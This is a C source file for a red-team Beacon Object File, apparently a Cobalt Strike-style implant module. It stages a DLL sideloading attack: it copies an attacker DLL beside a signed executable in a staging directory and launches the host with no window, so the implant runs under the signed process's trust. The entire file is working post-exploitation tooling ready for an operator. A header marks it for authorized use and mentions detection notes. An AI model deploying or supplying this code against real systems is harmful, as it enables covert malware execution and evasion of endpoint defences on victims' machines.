/* stage.c — Sprint 3 DLL-sideload stager BOF.
 *
 * Stages a classic DLL search-order hijack: drops a legitimately *signed* host
 * executable and an attacker DLL side by side in a staging directory, then
 * launches the host from that directory. Because the application directory is
 * first in the default DLL search order, the host loads the attacker DLL under
 * the trust and process image of the signed binary — the implant runs inside a
 * signed, reputable process.
 *
 * The signed host and the payload DLL are assumed already present on disk
 * (staged by an earlier download/upload step); this BOF does the placement +
 * launch. The payload DLL must be named exactly the DLL the host resolves by
 * relative name (operator supplies that name).
 *
 * Args (packed by the operator via BeaconData):
 *   <str stagingDir> <str hostExeSrc> <str hostExeName> <str dllSrc> <str dllName>
 *
 * AUTHORIZED USE ONLY. Detection: README.md (signed EXE loading an unsigned DLL
 * from a user-writable dir; image-load ETW with a hash-unknown module).
 */
#include "bofdefs.h"

#ifdef _WIN32

/* Freestanding path join: dst = dir "\" name, NUL-terminated. Returns length.
 * cap is the size of dst including room for the terminator. */
static u64 join_path(char *dst, u64 cap, const char *dir, const char *name) {
    u64 n = 0;
    for (const char *p = dir; *p && n < cap - 1; p++) dst[n++] = *p;
    if (n && dst[n - 1] != '\\' && dst[n - 1] != '/' && n < cap - 1) dst[n++] = '\\';
    for (const char *p = name; *p && n < cap - 1; p++) dst[n++] = *p;
    dst[n] = 0;
    return n;
}

static char *arg_str(datap *parser) {
    int n = 0;
    char *s = BeaconDataExtract(parser, &n);
    return (s && n > 0) ? s : 0;
}

void go(char *args, int len) {
    datap parser;
    BeaconDataParse(&parser, args, len);

    char *stagingDir = arg_str(&parser);
    char *hostSrc    = arg_str(&parser);
    char *hostName   = arg_str(&parser);
    char *dllSrc     = arg_str(&parser);
    char *dllName    = arg_str(&parser);

    if (!stagingDir || !hostSrc || !hostName || !dllSrc || !dllName) {
        BeaconPrintf(CALLBACK_ERROR,
            "usage: sideload <stagingDir> <hostExeSrc> <hostExeName> <dllSrc> <dllName>");
        return;
    }

    if (!KERNEL32$CreateDirectoryA(stagingDir, 0)) {
        DWORD e = KERNEL32$GetLastError();
        if (e != ERROR_ALREADY_EXISTS) {
            BeaconPrintf(CALLBACK_ERROR, "CreateDirectory(%s) failed: %lu", stagingDir, e);
            return;
        }
    }

    char hostDst[520];
    char dllDst[520];
    join_path(hostDst, sizeof(hostDst), stagingDir, hostName);
    join_path(dllDst, sizeof(dllDst), stagingDir, dllName);

    /* Payload DLL first, then the signed host — so the host never wins a race
     * against a not-yet-present DLL if something launches it early. */
    if (!KERNEL32$CopyFileA(dllSrc, dllDst, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "CopyFile(dll -> %s) failed: %lu", dllDst, KERNEL32$GetLastError());
        return;
    }
    if (!KERNEL32$CopyFileA(hostSrc, hostDst, 0)) {
        BeaconPrintf(CALLBACK_ERROR, "CopyFile(host -> %s) failed: %lu", hostDst, KERNEL32$GetLastError());
        return;
    }

    STARTUPINFOA si;
    for (u64 i = 0; i < sizeof(si); i++) ((u8 *)&si)[i] = 0;
    si.cb = sizeof(si);
    PROCESS_INFORMATION pi;
    for (u64 i = 0; i < sizeof(pi); i++) ((u8 *)&pi)[i] = 0;

    /* Launch the signed host with its working directory = the staging dir so
     * the application-directory search-order entry resolves to our DLL. */
    BOOL ok = KERNEL32$CreateProcessA(hostDst, 0, 0, 0, 0,
        CREATE_NO_WINDOW, 0, stagingDir, &si, &pi);
    if (!ok) {
        BeaconPrintf(CALLBACK_ERROR, "CreateProcess(%s) failed: %lu", hostDst, KERNEL32$GetLastError());
        return;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "sideload staged: %s + %s -> pid %lu",
                 hostDst, dllDst, pi.dwProcessId);
    KERNEL32$CloseHandle(pi.hThread);
    KERNEL32$CloseHandle(pi.hProcess);
}

#else
void go(char *args, int len) { (void)args; (void)len; }
#endif
